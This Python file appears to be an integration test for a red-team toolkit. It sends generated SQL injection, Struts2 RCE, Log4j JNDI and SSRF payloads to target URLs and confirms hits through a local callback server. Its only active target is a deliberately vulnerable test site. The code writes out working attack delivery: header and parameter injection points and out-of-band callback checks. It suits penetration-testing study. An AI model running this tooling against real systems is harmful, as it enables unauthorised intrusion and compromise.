"""
Red Team Integration Test
测试完整的红队功能：Payload生成 → 发送 → 验证
"""

import asyncio
import aiohttp
from typing import Dict, List
from exploit_engine import ExploitEngine
from exploit_validator import ExploitValidator
from callback_server import CallbackServer


class RedTeamTester:
    """红队集成测试器"""
    
    def __init__(self):
        self.exploit_engine = ExploitEngine()
        self.validator = ExploitValidator()
        self.callback_server = None
        self.results = []
    
    async def setup(self):
        """初始化"""
        # 启动回调服务器
        self.callback_server = CallbackServer('127.0.0.1', 8888)
        await self.callback_server.start()
        self.validator.callback_server = self.callback_server
        print("✅ Callback server started on http://127.0.0.1:8888")
    
    async def test_sql_injection(self, target_url: str):
        """测试SQL注入"""
        print(f"\n🎯 Testing SQL Injection on {target_url}")
        
        # 生成exploit
        exploits = self.exploit_engine.generate_exploit('SQLI-GENERIC', {
            'url': target_url,
            'vuln_type': 'sqli',
            'columns': 3,
            'db_type': 'mysql'
        })
        
        print(f"Generated {len(exploits)} exploits")
        
        # 测试每个exploit
        for exploit in exploits:
            print(f"\n  Testing: {exploit.name}")
            
            # 发送payload
            async with aiohttp.ClientSession() as session:
                for i, payload in enumerate(exploit.payloads[:3], 1):  # 只测试前3个
                    test_url = f"{target_url}?id={payload}"
                    print(f"    Payload {i}: {payload[:50]}...")
                    
                    try:
                        async with session.get(test_url, timeout=10) as resp:
                            response_text = await resp.text()
                            
                            # 验证
                            success = self.validator.validate_sqli(
                                response_text, 
                                'union' if 'UNION' in exploit.name else 'time'
                            )
                            
                            if success:
                                print(f"    ✅ VERIFIED! SQL Injection successful")
                                self.results.append({
                                    'target': target_url,
                                    'exploit': exploit.name,
                                    'payload': payload,
                                    'verified': True
                                })
                                return True
                            else:
                                print(f"    ❌ Not verified")
                    
                    except Exception as e:
                        print(f"    ⚠️  Error: {e}")
        
        return False
    
    async def test_struts2_rce(self, target_url: str):
        """测试Struts2 RCE"""
        print(f"\n🎯 Testing Struts2 RCE on {target_url}")
        
        # 生成exploit
        exploits = self.exploit_engine.generate_exploit('CVE-2023-50164', {
            'url': target_url,
            'framework': 'struts2'
        })
        
        print(f"Generated {len(exploits)} exploits")
        
        for exploit in exploits:
            print(f"\n  Testing: {exploit.name}")
            
            async with aiohttp.ClientSession() as session:
                for i, payload in enumerate(exploit.payloads[:2], 1):
                    print(f"    Payload {i}: {payload[:80]}...")
                    
                    try:
                        # S2-045: Content-Type注入
                        headers = {
                            'Content-Type': payload
                        }
                        
                        async with session.post(target_url, headers=headers, timeout=10) as resp:
                            response_text = await resp.text()
                            
                            # 验证RCE
                            success = self.validator.validate_rce(response_text, 'root')
                            
                            if success:
                                print(f"    ✅ VERIFIED! Struts2 RCE successful")
                                self.results.append({
                                    'target': target_url,
                                    'exploit': exploit.name,
                                    'verified': True
                                })
                                return True
                            else:
                                print(f"    ❌ Not verified")
                    
                    except Exception as e:
                        print(f"    ⚠️  Error: {e}")
        
        return False
    
    async def test_log4j_jndi(self, target_url: str):
        """测试Log4j JNDI注入"""
        print(f"\n🎯 Testing Log4j JNDI on {target_url}")
        
        # 生成回调URL
        callback_id, callback_url = self.callback_server.generate_unique_url(
            'CVE-2021-44228',
            target_url
        )
        
        # 生成exploit
        exploits = self.exploit_engine.generate_exploit('CVE-2021-44228', {
            'url': target_url,
            'framework': 'log4j',
            'callback_url': callback_url.replace('http://', '')
        })
        
        print(f"Generated {len(exploits)} exploits")
        print(f"Callback URL: {callback_url}")
        
        for exploit in exploits:
            print(f"\n  Testing: {exploit.name}")
            
            async with aiohttp.ClientSession() as session:
                for i, payload in enumerate(exploit.payloads[:3], 1):
                    print(f"    Payload {i}: {payload}")
                    
                    try:
                        # 在多个位置注入
                        headers = {
                            'User-Agent': payload,
                            'X-Api-Version': payload,
                            'Referer': payload
                        }
                        
                        async with session.get(target_url, headers=headers, timeout=5) as resp:
                            await resp.text()
                        
                        # 等待回调
                        print(f"    Waiting for callback...")
                        await asyncio.sleep(3)
                        
                        # 验证回调
                        success = self.validator.validate_ssrf(callback_id, timeout=2)
                        
                        if success:
                            print(f"    ✅ VERIFIED! Log4j JNDI successful")
                            self.results.append({
                                'target': target_url,
                                'exploit': exploit.name,
                                'payload': payload,
                                'verified': True,
                                'callback_received': True
                            })
                            return True
                        else:
                            print(f"    ❌ No callback received")
                    
                    except Exception as e:
                        print(f"    ⚠️  Error: {e}")
        
        return False
    
    async def test_ssrf(self, target_url: str):
        """测试SSRF"""
        print(f"\n🎯 Testing SSRF on {target_url}")
        
        # 生成回调URL
        callback_id, callback_url = self.callback_server.generate_unique_url(
            'SSRF-GENERIC',
            target_url
        )
        
        # 生成exploit
        exploits = self.exploit_engine.generate_exploit('SSRF-GENERIC', {
            'url': target_url,
            'vuln_type': 'ssrf',
            'cloud_provider': 'aws'
        })
        
        print(f"Generated {len(exploits)} exploits")
        print(f"Callback URL: {callback_url}")
        
        for exploit in exploits:
            print(f"\n  Testing: {exploit.name}")
            
            async with aiohttp.ClientSession() as session:
                # 测试回调payload
                test_payload = callback_url
                print(f"    Testing callback: {test_payload}")
                
                try:
                    # 常见SSRF参数
                    params = {
                        'url': test_payload,
                        'target': test_payload,
                        'redirect': test_payload,
                        'link': test_payload
                    }
                    
                    async with session.get(target_url, params=params, timeout=5) as resp:
                        await resp.text()
                    
                    # 等待回调
                    print(f"    Waiting for callback...")
                    await asyncio.sleep(3)
                    
                    # 验证回调
                    success = self.validator.validate_ssrf(callback_id, timeout=2)
                    
                    if success:
                        print(f"    ✅ VERIFIED! SSRF successful")
                        self.results.append({
                            'target': target_url,
                            'exploit': exploit.name,
                            'verified': True,
                            'callback_received': True
                        })
                        return True
                    else:
                        print(f"    ❌ No callback received")
                
                except Exception as e:
                    print(f"    ⚠️  Error: {e}")
        
        return False
    
    async def run_all_tests(self):
        """运行所有测试"""
        print("=" * 60)
        print("🔥 Red Team Integration Test")
        print("=" * 60)
        
        await self.setup()
        
        # 测试目标列表
        targets = {
            'SQL Injection': 'http://testphp.vulnweb.com/artists.php',
            # 'Struts2 RCE': 'http://localhost:8080/struts2-showcase/',
            # 'Log4j JNDI': 'http://localhost:8080/log4j-app/',
        }
        
        # 运行测试
        for test_name, target_url in targets.items():
            print(f"\n{'=' * 60}")
            print(f"Test: {test_name}")
            print(f"{'=' * 60}")
            
            try:
                if 'SQL' in test_name:
                    await self.test_sql_injection(target_url)
                elif 'Struts2' in test_name:
                    await self.test_struts2_rce(target_url)
                elif 'Log4j' in test_name:
                    await self.test_log4j_jndi(target_url)
                elif 'SSRF' in test_name:
                    await self.test_ssrf(target_url)
            
            except Exception as e:
                print(f"❌ Test failed: {e}")
        
        # 打印结果
        print(f"\n{'=' * 60}")
        print("📊 Test Results")
        print(f"{'=' * 60}")
        print(f"Total tests: {len(targets)}")
        print(f"Verified: {len([r for r in self.results if r.get('verified')])}")
        print(f"Failed: {len(targets) - len([r for r in self.results if r.get('verified')])}")
        
        if self.results:
            print(f"\n✅ Verified Exploits:")
            for result in self.results:
                if result.get('verified'):
                    print(f"  - {result['exploit']} on {result['target']}")
        
        # 停止回调服务器
        await self.callback_server.stop()


async def main():
    """主函数"""
    tester = RedTeamTester()
    await tester.run_all_tests()


if __name__ == '__main__':
    asyncio.run(main())
